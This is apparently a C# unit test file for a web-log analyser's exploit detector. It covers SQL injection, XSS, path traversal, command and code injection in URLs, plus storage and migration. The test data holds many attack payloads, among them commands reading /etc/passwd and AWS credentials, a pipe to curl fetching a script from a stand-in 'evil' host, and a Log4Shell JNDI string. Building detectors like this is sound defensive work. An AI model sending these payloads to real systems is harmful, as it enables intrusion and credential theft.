using Microsoft.Data.Sqlite;
using NetLogEyes.Core.Analysis;
using NetLogEyes.Core.Filtering;
using NetLogEyes.Core.Storage;

namespace NetLogEyes.Core.Tests;

// The raw log's Threat signal: an exploit attempt in the URL or query string
// (ThreatSignals), precision-first, stored once per distinct URL and query
// string (uris.threat, queries.threat) and usable like any column.

public class ThreatSignalsClassifierTests
{
    [Theory]
    // ---- SQL injection ----
    [InlineData("/0'XOR(if(now()=sysdate(),sleep(8*1),0))XOR'Z", "SQL injection")] // the real ffuf probe
    [InlineData("id=1+UNION+SELECT+pwd+FROM+users", "SQL injection")]              // '+' as space
    [InlineData("?q=1' OR '1'='1", "SQL injection")]
    [InlineData("?id=5 AND 1=1", "SQL injection")]
    [InlineData("?x=1;DROP TABLE users", null)]                                    // no quote before verb
    [InlineData("?name='; DROP TABLE users--", "SQL injection")]
    [InlineData("?u=admin'--", null)]                                              // a lone comment is not enough
    [InlineData("?p=1 AND SLEEP(5)", "SQL injection")]
    [InlineData("?f=load_file('/etc/passwd')", "SQL injection")]
    [InlineData("?c=1 UNION/**/SELECT 1", "SQL injection")]                        // comment between
    // ---- XSS ----
    [InlineData("?c=<script>alert(1)</script>", "Cross-site scripting")]
    [InlineData("?c=%3Cscript%3Ealert(1)%3C/script%3E", "Cross-site scripting")]   // encoded
    [InlineData("?next=javascript:alert(1)", "Cross-site scripting")]
    [InlineData("?x=<img src=x onerror=alert(1)>", "Cross-site scripting")]
    [InlineData("?t=document.cookie", "Cross-site scripting")]
    // ---- Path traversal / LFI ----
    [InlineData("?file=../../../../etc/passwd", "Path traversal")]
    [InlineData("?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "Path traversal")]            // encoded
    [InlineData("?f=%252e%252e%252f%252e%252e%252f", "Path traversal")]            // double-encoded
    [InlineData("?p=php://filter/convert.base64-encode/resource=index", "Path traversal")]
    [InlineData("/foo/../bar", null)]                                              // one level up is not a threat
    // ---- Command injection ----
    [InlineData("?host=127.0.0.1;cat+/etc/passwd", "Command injection")]
    [InlineData("?x=`whoami`", "Command injection")]
    [InlineData("a=1&cmd=whoami", "Command injection")]                            // a web shell
    [InlineData("?cmd=cat+/etc/hosts", "Command injection")]
    [InlineData("?ip=192.0.2.1;id", "Command injection")]
    [InlineData("?ip=192.0.2.1%26%26id", "Command injection")]                       // an encoded & is the value's
    [InlineData("?user=;id;", "Command injection")]
    [InlineData("cmd=add&name=%27;id;%27", "Command injection")]
    [InlineData("1+1&&cat+~/.aws/credentials+1", "Command injection")]             // these four from a real log
    [InlineData("log=;echo%20abc%20|%20id", "Command injection")]
    [InlineData("a=1&proto=;ls>/tmp/a.html;", "Command injection")]
    [InlineData("mdc=echo%20YWJj%7Cbase64%20-d", "Command injection")]
    [InlineData("a=1&&id=7&&cat=3", null)]
    [InlineData("?f=x|cat${IFS}/etc/hosts", "Command injection")]
    [InlineData("?f=/./etc/./passwd", "Path traversal")]
    [InlineData("?id=1 union all select null,null", "SQL injection")]
    [InlineData("?id=1' union select user()", "SQL injection")]
    [InlineData("?id=1'; select pwd from users", "SQL injection")]
    [InlineData("?u=javascript://%250aalert(1)", "Cross-site scripting")]
    [InlineData("page=2&id=7", null)]                                              // a parameter's name isn't a command
    [InlineData("?m=12&cat=3&cmd=list", null)]
    [InlineData("?cmd=|curl http://evil/sh", "Command injection")]
    // ---- Code injection / RCE ----
    [InlineData("?x=${jndi:ldap://evil/a}", "Code injection")]                     // Log4Shell
    [InlineData("?p=eval(base64_decode('...'))", "Code injection")]
    // ---- benign: must NOT flag (precision-first) ----
    [InlineData("/blog/shell-scripting/", null)]
    [InlineData("/products/union-jack-flags/", null)]
    [InlineData("/about", null)]
    [InlineData("?category=books&sort=price", null)]
    [InlineData("?q=how+to+select+a+laptop", null)]
    [InlineData("?onload=1&tab=home", null)]                                       // a param merely named "on..."
    [InlineData("?redirect=https://example.com/page", null)]
    [InlineData("/images/photo.jpg", null)]
    [InlineData("", null)]
    [InlineData(null, null)]
    public void Detects_attack_syntax_not_keywords(string? value, string? category) =>
        Assert.Equal(category, ThreatSignals.Detect(value));

    [Fact]
    public void Of_prefers_the_path_then_the_query()
    {
        Assert.Equal("SQL injection", ThreatSignals.Of("/x' OR '1'='1", null));
        Assert.Equal("Cross-site scripting", ThreatSignals.Of("/clean", "c=<script>x</script>"));
        Assert.Null(ThreatSignals.Of("/clean", "page=2"));
        // The path wins when both look like attacks.
        Assert.Equal("Cross-site scripting", ThreatSignals.Of("/<script>x</script>", "id=1 OR 1=1"));
    }

    [Fact]
    public void All_is_distinct_and_the_explanation_names_the_kinds()
    {
        Assert.Equal(ThreatSignals.All.Count, ThreatSignals.All.Distinct().Count());
        Assert.Contains("exploit", ThreatSignals.Explanation, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void The_query_language_knows_threat_and_its_aliases()
    {
        foreach (var name in new[] { "threat", "THREAT", "attack", "exploit" })
            Assert.Equal(RawColumn.Threat, RawQuery.FindColumn(name)?.Column);
        Assert.Equal(FilterField.Threat, RawLog.FilterFieldFor(RawColumn.Threat));
        Assert.True(RawQuery.Parse("threat != '' and status = 200").Ok);
        Assert.True(RawQuery.Parse("threat in ('SQL injection', 'XSS')").Ok);
    }
}

public class ThreatColumnTests
{
    // Seven lines appended to the generated (benign) site: one per category,
    // plus one clean. Payloads carry no spaces so each is one W3C field.
    private const string Attacks =
        "2026-11-01 10:00:01 192.0.2.1 GET /0'XOR(if(now()=sysdate(),sleep(8*1),0))XOR'Z - 443 - 198.51.100.10 ffuf/1.0 - 404 0 0 5\r\n" +
        "2026-11-01 10:00:02 192.0.2.1 GET /search id=1+UNION+SELECT+pwd+FROM+users 443 - 198.51.100.11 sqlmap/1.0 - 200 0 0 7\r\n" +
        "2026-11-01 10:00:03 192.0.2.1 GET /comment c=<script>alert(1)</script> 443 - 198.51.100.12 Mozilla/5.0 - 200 0 0 3\r\n" +
        "2026-11-01 10:00:04 192.0.2.1 GET /dl file=../../../../etc/passwd 443 - 198.51.100.13 curl/8.0 - 404 0 0 2\r\n" +
        "2026-11-01 10:00:05 192.0.2.1 GET /ping host=127.0.0.1;cat+/etc/passwd 443 - 198.51.100.14 curl/8.0 - 500 0 0 9\r\n" +
        "2026-11-01 10:00:06 192.0.2.1 GET /app x=${jndi:ldap://evil/a} 443 - 198.51.100.15 Mozilla/5.0 - 404 0 0 4\r\n" +
        "2026-11-01 10:00:07 192.0.2.1 GET /about - 443 - 198.51.100.16 Mozilla/5.0 - 200 0 0 3\r\n";

    private static Fixture WithAttacks() => new Fixture(days: 1, seed: 5).Then(f =>
    {
        var file = Directory.GetFiles(f.Logs).OrderBy(x => x).Last();
        File.AppendAllText(file, Attacks);
        f.Store.Import(f.Source.Id);
    });

    private static List<RawRow> AllRows(Fixture fx) =>
        new RawLog(fx.Store).Rows(new RawLogQuery { Scope = fx.Scope(), Limit = 10_000_000 }).ToList();

    [Fact]
    public void Each_lines_threat_is_the_effective_signal_of_its_url_and_query()
    {
        using var fx = WithAttacks();
        var rows = AllRows(fx);
        // Every row agrees with the classifier over its path and query.
        Assert.All(rows, r => Assert.Equal(ThreatSignals.Of(r.Page, r.Query) ?? "", r.Threat));
        // The six crafted attacks are flagged with the right category...
        string Threat(string page) => rows.Single(r => r.Page == page).Threat;
        Assert.Equal("SQL injection", Threat("/0'XOR(if(now()=sysdate(),sleep(8*1),0))XOR'Z"));
        Assert.Equal("SQL injection", Threat("/search"));
        Assert.Equal("Cross-site scripting", Threat("/comment"));
        Assert.Equal("Path traversal", Threat("/dl"));
        Assert.Equal("Command injection", Threat("/ping"));
        Assert.Equal("Code injection", Threat("/app"));
        // ...and the clean line, and all the generated traffic, are not.
        Assert.Equal("", Threat("/about"));
        Assert.Contains(rows, r => r.Threat == "");
    }

    [Fact]
    public void Threat_is_stored_once_per_url_and_query_with_no_nulls()
    {
        using var fx = WithAttacks();
        foreach (var table in new[] { "uris", "queries" })
            using (var cmd = fx.Store.Cmd($"SELECT COUNT(*) FROM {table} WHERE threat IS NULL"))
                Assert.Equal(0L, (long)cmd.ExecuteScalar()!);
        using (var cmd = fx.Store.Cmd("SELECT value FROM meta WHERE key = 'threat_rules'"))
            Assert.Equal(ThreatSignals.Version.ToString(), cmd.ExecuteScalar());
    }

    [Fact]
    public void Show_only_hide_and_pattern_filters_by_threat()
    {
        using var fx = WithAttacks();
        var raw = new RawLog(fx.Store);
        var rows = AllRows(fx);
        List<long> Ids(Func<RawRow, bool> w) => rows.Where(w).Select(r => r.Id).OrderBy(x => x).ToList();
        List<long> Filtered(params FilterDefinition[] f) =>
            raw.Rows(new RawLogQuery { Scope = fx.Scope(false, f), Limit = 10_000_000 }).Select(r => r.Id).OrderBy(x => x).ToList();
        FilterDefinition F(string v, FilterAction a = FilterAction.ShowOnly) => new() { Field = FilterField.Threat, Value = v, Action = a };

        Assert.Equal(Ids(r => r.Threat == "SQL injection"), Filtered(F("SQL injection")));
        Assert.Equal(Ids(r => r.Threat == "SQL injection"), Filtered(F("sql injection")));   // any case
        // Every attack: threat is not clean. Done as "hide the clean ones".
        Assert.Equal(Ids(r => r.Threat != ""), Filtered(F("", FilterAction.Hide)));
        // Two categories widen each other.
        Assert.Equal(Ids(r => r.Threat is "SQL injection" or "Cross-site scripting"),
            Filtered(F("SQL injection"), F("Cross-site scripting")));
        // "Show only clean" is the complement of "any attack".
        Assert.Equal(Ids(r => r.Threat == ""), Filtered(F("")));
    }

    [Fact]
    public void The_query_language_filters_by_threat()
    {
        using var fx = WithAttacks();
        var raw = new RawLog(fx.Store);
        var rows = AllRows(fx);
        List<long> Ids(Func<RawRow, bool> w) => rows.Where(w).Select(r => r.Id).OrderBy(x => x).ToList();
        List<long> Q(string text) => raw.Rows(new RawLogQuery
        {
            Scope = fx.Scope(false, new FilterDefinition { Field = FilterField.RawQuery, Value = text }),
            Limit = 10_000_000,
        }).Select(r => r.Id).OrderBy(x => x).ToList();

        Assert.Equal(Ids(r => r.Threat != ""), Q("threat != ''"));
        Assert.Equal(Ids(r => r.Threat == "SQL injection"), Q("threat = 'SQL injection'"));
        Assert.Equal(Ids(r => r.Threat is "SQL injection" or "Path traversal"),
            Q("threat in ('SQL injection', 'Path traversal')"));
        Assert.Equal(Ids(r => r.Threat != "" && r.Status >= 400), Q("threat != '' and status >= 400"));
        Assert.Equal(Ids(r => r.Threat.Contains("injection")), Q("exploit contains 'injection'"));
    }

    [Fact]
    public void Lists_each_threat_with_its_count_and_sorts_by_it()
    {
        using var fx = WithAttacks();
        var raw = new RawLog(fx.Store);
        var rows = AllRows(fx);
        var values = raw.DistinctValues(fx.Scope().With(forRawLog: true), RawColumn.Threat);
        var expected = rows.GroupBy(r => r.Threat).ToDictionary(g => g.Key, g => (long)g.Count());
        Assert.Equal(expected.Count, values.Count);
        foreach (var v in values) Assert.Equal(expected[v.Value], v.Count);
        Assert.Contains(values, v => v.Value == "SQL injection" && v.Count == 2);
        Assert.Contains(values, v => v.Value == "");   // the clean lines

        foreach (var desc in new[] { false, true })
        {
            var q = new RawLogQuery { Scope = fx.Scope(), SortBy = RawColumn.Threat, Descending = desc, Limit = 10_000_000 };
            var shown = raw.Rows(q).Select(r => r.Threat).ToList();
            var sorted = desc ? shown.OrderByDescending(t => t, StringComparer.Ordinal).ToList()
                : shown.OrderBy(t => t, StringComparer.Ordinal).ToList();
            Assert.Equal(sorted, shown);
            Assert.Equal(sorted, raw.AllRows(q).Select(r => r.Threat).ToList());
        }
    }

    [Fact]
    public void The_expanded_line_carries_the_threat()
    {
        using var fx = WithAttacks();
        var raw = new RawLog(fx.Store);
        var sqli = AllRows(fx).First(r => r.Threat == "SQL injection");
        Assert.Equal("SQL injection", raw.Detail(sqli.Id)!.Row.Threat);
    }
}

public class ThreatColumnMigrationTests
{
    [Fact]
    public void A_schema_4_database_gets_threats_when_opened()
    {
        using var fx = new Fixture(days: 1, seed: 8).Then(f =>
        {
            var file = Directory.GetFiles(f.Logs).OrderBy(x => x).Last();
            File.AppendAllText(file,
                "2026-11-01 09:00:00 192.0.2.1 GET /x id=1+OR+1=1 443 - 203.0.113.9 Mozilla/5.0 - 200 0 0 4\r\n");
            f.Store.Import(f.Source.Id);
        });
        var path = fx.Store.Path;
        fx.Store.Dispose();

        using (var db = new SqliteConnection($"Data Source={path};Pooling=False"))
        {
            db.Open();
            using var cmd = db.CreateCommand();
            // What a version 4 database looks like (no threat columns yet).
            cmd.CommandText = """
                DROP INDEX IF EXISTS ix_uris_unthreat; DROP INDEX IF EXISTS ix_queries_unthreat;
                DROP INDEX IF EXISTS ix_uris_threat; DROP INDEX IF EXISTS ix_queries_threat;
                ALTER TABLE uris DROP COLUMN threat; ALTER TABLE queries DROP COLUMN threat;
                DELETE FROM meta WHERE key = 'threat_rules';
                UPDATE meta SET value = '4' WHERE key = 'schema';
                """;
            cmd.ExecuteNonQuery();
        }

        using var store = new LogStore(path);
        Assert.Equal(Schema.Version, store.SchemaVersion);
        foreach (var table in new[] { "uris", "queries" })
            using (var cmd = store.Cmd($"SELECT COUNT(*) FROM {table} WHERE threat IS NULL"))
                Assert.Equal(0L, (long)cmd.ExecuteScalar()!);
        var row = new RawLog(store).Rows(new RawLogQuery { Scope = fx.Scope(), Limit = 1_000_000 })
            .Single(r => r.Page == "/x");
        Assert.Equal("SQL injection", row.Threat);
    }

    [Fact]
    public void Changed_rules_work_every_threat_out_again()
    {
        using var fx = new Fixture(days: 1, seed: 4).Then(f => f.Store.Import(f.Source.Id));
        var path = fx.Store.Path;
        // As if an older ruleset had flagged a clean path.
        fx.Store.Exec("UPDATE uris SET threat = 'SQL injection'");
        fx.Store.Exec("UPDATE meta SET value = '0' WHERE key = 'threat_rules'");
        fx.Store.Dispose();

        using var store = new LogStore(path);
        using (var cmd = store.Cmd("SELECT text, threat FROM uris"))
        using (var r = cmd.ExecuteReader())
            while (r.Read()) Assert.Equal(ThreatSignals.Detect(r.GetString(0)) ?? "", r.GetString(1));
        using (var cmd = store.Cmd("SELECT value FROM meta WHERE key = 'threat_rules'"))
            Assert.Equal(ThreatSignals.Version.ToString(), cmd.ExecuteScalar());
    }
}
